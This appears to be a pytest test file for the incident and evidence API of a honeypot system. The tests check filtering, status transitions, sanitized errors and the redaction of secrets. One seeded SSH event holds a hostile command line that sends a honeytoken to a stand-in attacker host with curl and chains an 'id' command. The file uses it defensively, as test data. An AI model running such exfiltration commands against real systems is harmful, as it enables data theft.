"""Integration and error-handling tests for HoneyTrace Incident API endpoints."""

from __future__ import annotations

from collections.abc import Generator
from datetime import datetime, timedelta, timezone
from unittest.mock import MagicMock
from uuid import UUID, uuid4

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.exc import OperationalError, SQLAlchemyError
from sqlalchemy.orm import Session

from app.core.config import get_settings
from app.database.connection import dispose_engine, get_db, get_engine
from app.main import create_app
from app.models import Alert, BehavioralFingerprint, Event, FingerprintLink, Incident
from app.services.evidence_service import UNTRUSTED_DATA_NOTICE


@pytest.fixture()
def db_session() -> Generator[Session, None, None]:
    """Provide an isolated PostgreSQL session wrapped in a rolled-back transaction."""
    get_settings.cache_clear()
    engine = get_engine()
    connection = engine.connect()
    outer_transaction = connection.begin()
    session = Session(bind=connection, join_transaction_mode="create_savepoint")
    try:
        yield session
    finally:
        session.close()
        outer_transaction.rollback()
        connection.close()
        dispose_engine()
        get_settings.cache_clear()


@pytest.fixture()
def client(db_session: Session) -> Generator[TestClient, None, None]:
    """Provide a FastAPI TestClient wired to the isolated PostgreSQL session."""
    app = create_app()

    def override_get_db() -> Generator[Session, None, None]:
        yield db_session

    app.dependency_overrides[get_db] = override_get_db
    with TestClient(app) as test_client:
        yield test_client
    app.dependency_overrides.clear()


def _seed_incident(
    db_session: Session,
    *,
    source_ip: str = "203.0.113.80",
    simulation_id: str | None = None,
    severity: str = "high",
    status: str = "open",
    honeypot_ids: list[str] | None = None,
    last_seen: datetime | None = None,
) -> Incident:
    ts = last_seen or datetime(2099, 4, 1, 12, 0, tzinfo=timezone.utc)
    sensors = honeypot_ids or ["http-honeypot", "ssh-decoy"]
    alerts = [
        Alert(
            rule_id="D001" if "http" in hp else "S002",
            title=f"Alert from {hp}",
            description=f"Test alert on {hp}",
            honeypot_id=hp,
            source_ip=source_ip,
            severity="medium",
            first_seen=ts,
            last_seen=ts,
            created_at=ts,
        )
        for hp in sensors
    ]
    incident = Incident(
        title=f"Cross-Honeypot Activity from {source_ip}",
        description=f"Correlated alerts across {', '.join(sensors)}",
        severity=severity,
        status=status,
        source_ip=source_ip,
        simulation_id=simulation_id,
        honeypot_ids=sorted(sensors),
        alert_count=len(alerts),
        first_seen=ts,
        last_seen=ts,
        created_at=ts,
        updated_at=ts,
    )
    incident.alerts = alerts
    db_session.add(incident)
    db_session.commit()
    db_session.refresh(incident)
    return incident


def test_list_incidents_filters_pagination_and_ordering(
    client: TestClient, db_session: Session
) -> None:
    """GET /api/v1/incidents supports newest-first ordering, all filters, and pagination."""
    base_ts = datetime(2099, 4, 1, 10, 0, tzinfo=timezone.utc)
    sim_target = f"sim-inc-list-{uuid4()}"
    i1 = _seed_incident(
        db_session,
        source_ip="198.51.100.10",
        simulation_id=sim_target,
        severity="high",
        status="open",
        honeypot_ids=["http-honeypot", "ssh-decoy"],
        last_seen=base_ts,
    )
    i2 = _seed_incident(
        db_session,
        source_ip="198.51.100.20",
        simulation_id=sim_target,
        severity="critical",
        status="investigating",
        honeypot_ids=["database-decoy", "http-honeypot"],
        last_seen=base_ts + timedelta(minutes=5),
    )

    all_resp = client.get("/api/v1/incidents", params={"simulation_id": sim_target})
    assert all_resp.status_code == 200
    assert [UUID(item["incident_id"]) for item in all_resp.json()] == [
        i2.incident_id,
        i1.incident_id,
    ]

    for key, val, expected_id in [
        ("severity", "high", i1.incident_id),
        ("status", "investigating", i2.incident_id),
        ("source_ip", "198.51.100.10", i1.incident_id),
        ("honeypot_id", "database-decoy", i2.incident_id),
    ]:
        resp = client.get(
            "/api/v1/incidents",
            params={"simulation_id": sim_target, key: val},
        )
        assert resp.status_code == 200
        assert [UUID(item["incident_id"]) for item in resp.json()] == [expected_id]

    p1 = client.get(
        "/api/v1/incidents",
        params={"simulation_id": sim_target, "skip": 0, "limit": 1},
    )
    p2 = client.get(
        "/api/v1/incidents",
        params={"simulation_id": sim_target, "skip": 1, "limit": 1},
    )
    assert p1.status_code == 200 and [UUID(x["incident_id"]) for x in p1.json()] == [i2.incident_id]
    assert p2.status_code == 200 and [UUID(x["incident_id"]) for x in p2.json()] == [i1.incident_id]

    assert client.get("/api/v1/incidents", params={"skip": -1}).status_code == 422
    assert client.get("/api/v1/incidents", params={"limit": 101}).status_code == 422
    assert client.get("/api/v1/incidents", params={"status": "closed"}).status_code == 422


def test_get_incident_details_and_404(
    client: TestClient, db_session: Session
) -> None:
    """GET /api/v1/incidents/{incident_id} returns metadata + alerts or 404."""
    inc = _seed_incident(db_session, honeypot_ids=["database-decoy", "http-honeypot"])

    resp = client.get(f"/api/v1/incidents/{inc.incident_id}")
    assert resp.status_code == 200
    body = resp.json()
    assert UUID(body["incident_id"]) == inc.incident_id
    assert body["honeypot_ids"] == ["database-decoy", "http-honeypot"]
    assert len(body["alerts"]) == 2
    assert {a["honeypot_id"] for a in body["alerts"]} == {
        "database-decoy",
        "http-honeypot",
    }

    assert client.get(f"/api/v1/incidents/{uuid4()}").status_code == 404
    assert client.get("/api/v1/incidents/not-a-uuid").status_code == 422


@pytest.mark.parametrize(
    ("initial_status", "target_status"),
    [
        ("open", "investigating"),
        ("investigating", "resolved"),
        ("investigating", "open"),
        ("open", "resolved"),
    ],
)
def test_patch_incident_status_valid_transitions(
    client: TestClient,
    db_session: Session,
    initial_status: str,
    target_status: str,
) -> None:
    """PATCH /api/v1/incidents/{incident_id}/status enforces valid transitions."""
    inc = _seed_incident(db_session, status=initial_status)

    resp = client.patch(
        f"/api/v1/incidents/{inc.incident_id}/status",
        json={"status": target_status},
    )
    assert resp.status_code == 200
    assert resp.json()["status"] == target_status


@pytest.mark.parametrize(
    ("initial_status", "target_status"),
    [
        ("resolved", "open"),
        ("resolved", "investigating"),
        ("resolved", "resolved"),
        ("open", "open"),
        ("investigating", "investigating"),
    ],
)
def test_patch_incident_status_invalid_transitions_and_404_422(
    client: TestClient,
    db_session: Session,
    initial_status: str,
    target_status: str,
) -> None:
    """PATCH rejects invalid transitions with 409, bad status with 422, and missing with 404."""
    inc = _seed_incident(db_session, status=initial_status)

    bad_transition = client.patch(
        f"/api/v1/incidents/{inc.incident_id}/status",
        json={"status": target_status},
    )
    assert bad_transition.status_code == 409

    bad_status = client.patch(
        f"/api/v1/incidents/{inc.incident_id}/status",
        json={"status": "closed"},
    )
    assert bad_status.status_code == 422

    missing = client.patch(
        f"/api/v1/incidents/{uuid4()}/status",
        json={"status": "investigating"},
    )
    assert missing.status_code == 404


def test_incident_endpoints_handle_database_errors_safely() -> None:
    """Incident endpoints return sanitized 503/500 responses on SQLAlchemy failures."""
    app = create_app()
    mock_session = MagicMock(spec=Session)

    def override_get_db() -> Generator[Session, None, None]:
        yield mock_session

    app.dependency_overrides[get_db] = override_get_db
    with TestClient(app) as test_client:
        mock_session.execute.side_effect = OperationalError(
            "SELECT * FROM incidents", {}, Exception("secret_pw_leak")
        )
        list_resp = test_client.get("/api/v1/incidents")
        assert list_resp.status_code == 503
        assert "secret_pw_leak" not in list_resp.text

        mock_session.execute.side_effect = SQLAlchemyError("secret_sql_detail")
        detail_resp = test_client.get(f"/api/v1/incidents/{uuid4()}")
        assert detail_resp.status_code == 500
        assert "secret_sql_detail" not in detail_resp.text

        existing_inc = Incident(
            title="Test",
            description="Test",
            severity="high",
            status="open",
            source_ip="203.0.113.1",
            honeypot_ids=["http-honeypot", "ssh-decoy"],
            alert_count=2,
            first_seen=datetime(2099, 4, 1, 10, 0, tzinfo=timezone.utc),
            last_seen=datetime(2099, 4, 1, 10, 0, tzinfo=timezone.utc),
        )
        mock_session.execute.side_effect = None
        mock_session.execute.return_value.scalar_one_or_none.return_value = existing_inc
        mock_session.commit.side_effect = SQLAlchemyError("secret_write_err")
        patch_resp = test_client.patch(
            f"/api/v1/incidents/{existing_inc.incident_id}/status",
            json={"status": "investigating"},
        )
        assert patch_resp.status_code == 500
        assert "secret_write_err" not in patch_resp.text
        mock_session.rollback.assert_called_once()
    app.dependency_overrides.clear()


def test_get_incident_evidence_ordering_dedup_redaction_mitre_and_no_side_effects(
    client: TestClient, db_session: Session
) -> None:
    """GET /api/v1/incidents/{id}/evidence returns sanitized, ordered evidence without side effects."""
    t0 = datetime(2099, 5, 1, 10, 0, tzinfo=timezone.utc)
    fake_htk = "htk_sim_" + "8" * 40
    source_ip = "203.0.113.85"

    # Shared event linked to two alerts + SSH command + DB SQL password query
    ev_shared_http = Event(
        honeypot_id="http-honeypot",
        event_type="http_request",
        timestamp_utc=t0,
        source_ip=source_ip,
        severity="low",
        threat_indicators=["Authorization: Bearer EvidenceBearerSecret", "sensitive_path"],
        details={
            "protocol": "http",
            "method": "GET",
            "path": f"/admin?secret=UrlSecret99&htk={fake_htk}",
            "status_code": 404,
            "query_param_names": ["secret", "htk"],
            "user_agent": "python-requests/2.31.0 Cookie: sessionid=LEAKED_COOKIE",
            "headers": {"Authorization": "Bearer HeaderSecretABC"},
            "body": "raw_password=BodySecret",
        },
    )
    ev_ssh = Event(
        honeypot_id="ssh-decoy",
        event_type="ssh_command",
        timestamp_utc=t0 + timedelta(seconds=15),
        source_ip=source_ip,
        session_id="ssh-ev-1",
        severity="medium",
        threat_indicators=[],
        details={
            "protocol": "ssh",
            "username": "admin",
            "command": f"curl --password CliSecretPass http://evil.example/{fake_htk}; id",
        },
    )
    ev_db = Event(
        honeypot_id="database-decoy",
        event_type="db_query",
        timestamp_utc=t0 + timedelta(seconds=30),
        source_ip=source_ip,
        severity="high",
        threat_indicators=[],
        details={
            "protocol": "database",
            "database": "honey",
            "username": "dbadmin",
            "auth_outcome": "success",
            "executed": False,
            "query": "SELECT * FROM users WHERE password = 'SqlLiteralSecretPassword'",
        },
    )
    db_session.add_all([ev_shared_http, ev_ssh, ev_db])
    db_session.flush()

    a_d002 = Alert(
        rule_id="D002",
        title="HTTP Path Scanning",
        description="HTTP scan detected",
        honeypot_id="http-honeypot",
        source_ip=source_ip,
        severity="high",
        first_seen=t0,
        last_seen=t0,
        created_at=t0,
        events=[ev_shared_http],
    )
    a_d001 = Alert(
        rule_id="D001",
        title="Sensitive Path Access",
        description="Sensitive path detected",
        honeypot_id="http-honeypot",
        source_ip=source_ip,
        severity="medium",
        first_seen=t0,
        last_seen=t0 + timedelta(seconds=1),
        created_at=t0 + timedelta(seconds=1),
        events=[ev_shared_http],
    )
    a_s002 = Alert(
        rule_id="S002",
        title="Unusual SSH Command",
        description="Suspicious SSH command",
        honeypot_id="ssh-decoy",
        source_ip=source_ip,
        severity="high",
        first_seen=t0 + timedelta(seconds=15),
        last_seen=t0 + timedelta(seconds=15),
        created_at=t0 + timedelta(seconds=15),
        events=[ev_ssh],
    )
    a_db001 = Alert(
        rule_id="DB001",
        title="Sensitive DB Query",
        description="Sensitive table query",
        honeypot_id="database-decoy",
        source_ip=source_ip,
        severity="medium",
        first_seen=t0 + timedelta(seconds=30),
        last_seen=t0 + timedelta(seconds=30),
        created_at=t0 + timedelta(seconds=30),
        events=[ev_db],
    )
    inc = Incident(
        title=f"Cross-Honeypot Activity from {source_ip}",
        description="Multi-honeypot test incident",
        severity="high",
        status="open",
        source_ip=source_ip,
        simulation_id=f"sim-ev-api-{uuid4()}",
        honeypot_ids=["database-decoy", "http-honeypot", "ssh-decoy"],
        alert_count=4,
        first_seen=t0,
        last_seen=t0 + timedelta(seconds=30),
        alerts=[a_d002, a_d001, a_s002, a_db001],
    )
    db_session.add(inc)
    db_session.commit()
    db_session.refresh(inc)

    counts_before = (
        len(db_session.execute(select(Incident)).scalars().all()),
        len(db_session.execute(select(Alert)).scalars().all()),
        len(db_session.execute(select(Event)).scalars().all()),
        len(db_session.execute(select(BehavioralFingerprint)).scalars().all()),
        len(db_session.execute(select(FingerprintLink)).scalars().all()),
    )

    resp = client.get(f"/api/v1/incidents/{inc.incident_id}/evidence")
    assert resp.status_code == 200
    body = resp.json()

    assert UUID(body["incident"]["incident_id"]) == inc.incident_id
    assert body["metadata"]["total_alerts"] == 4
    assert body["metadata"]["included_alerts"] == 4
    assert body["metadata"]["total_events"] == 3
    assert body["metadata"]["included_events"] == 3
    assert body["metadata"]["truncated"] is False
    assert body["metadata"]["untrusted_data_notice"] == UNTRUSTED_DATA_NOTICE

    # Chronological ordering & duplicate shared event elimination
    assert [UUID(ev["event_id"]) for ev in body["timeline"]] == [
        ev_shared_http.event_id,
        ev_ssh.event_id,
        ev_db.event_id,
    ]
    assert [ev["protocol"] for ev in body["timeline"]] == ["http", "ssh", "database"]
    assert set(body["timeline"][0]["linked_rule_ids"]) == {"D001", "D002"}

    # Raw details / secrets / honeytokens excluded
    raw_text = resp.text
    for forbidden in (
        fake_htk,
        "EvidenceBearerSecret",
        "UrlSecret99",
        "LEAKED_COOKIE",
        "HeaderSecretABC",
        "BodySecret",
        "CliSecretPass",
        "SqlLiteralSecretPassword",
    ):
        assert forbidden not in raw_text
    assert "headers" not in body["timeline"][0]["observed_details"]
    assert "body" not in body["timeline"][0]["observed_details"]

    # MITRE summary includes mapped suspected techniques (T1595.003, T1059.004) without unmapped rules
    assert [entry["technique_id"] for entry in body["mitre_summary"]] == ["T1595.003", "T1059.004"]
    assert all(entry["mapping_status"] == "suspected" for entry in body["mitre_summary"])

    # Truncation query parameters (max_alerts, max_events)
    trunc_resp = client.get(
        f"/api/v1/incidents/{inc.incident_id}/evidence",
        params={"max_alerts": 2, "max_events": 1},
    )
    assert trunc_resp.status_code == 200
    trunc_body = trunc_resp.json()
    assert trunc_body["metadata"]["total_alerts"] == 4
    assert trunc_body["metadata"]["included_alerts"] == 2
    assert trunc_body["metadata"]["total_events"] == 3
    assert trunc_body["metadata"]["included_events"] == 1
    assert trunc_body["metadata"]["truncated"] is True
    assert trunc_body["metadata"]["alerts_truncated"] is True
    assert trunc_body["metadata"]["events_truncated"] is True

    # Invalid bounds rejected cleanly with 422, missing incident -> 404
    for bad_params in [{"max_alerts": 0}, {"max_alerts": 26}, {"max_events": 0}, {"max_events": 101}]:
        assert (
            client.get(
                f"/api/v1/incidents/{inc.incident_id}/evidence", params=bad_params
            ).status_code
            == 422
        )
    assert client.get(f"/api/v1/incidents/{uuid4()}/evidence").status_code == 404

    # Verify zero database side effects from GET requests
    counts_after = (
        len(db_session.execute(select(Incident)).scalars().all()),
        len(db_session.execute(select(Alert)).scalars().all()),
        len(db_session.execute(select(Event)).scalars().all()),
        len(db_session.execute(select(BehavioralFingerprint)).scalars().all()),
        len(db_session.execute(select(FingerprintLink)).scalars().all()),
    )
    assert counts_after == counts_before


def test_incident_evidence_endpoint_handles_database_errors_safely() -> None:
    """GET /api/v1/incidents/{id}/evidence translates DB failures to sanitized 503/500."""
    app = create_app()
    mock_session = MagicMock(spec=Session)

    def override_get_db() -> Generator[Session, None, None]:
        yield mock_session

    app.dependency_overrides[get_db] = override_get_db
    with TestClient(app) as test_client:
        mock_session.execute.side_effect = OperationalError(
            "SELECT * FROM incidents", {}, Exception("db down secret_ev_pw")
        )
        resp_503 = test_client.get(f"/api/v1/incidents/{uuid4()}/evidence")
        assert resp_503.status_code == 503
        assert "secret_ev_pw" not in resp_503.text

        mock_session.execute.side_effect = SQLAlchemyError("read error secret_ev_sql")
        resp_500 = test_client.get(f"/api/v1/incidents/{uuid4()}/evidence")
        assert resp_500.status_code == 500
        assert "secret_ev_sql" not in resp_500.text

    app.dependency_overrides.clear()
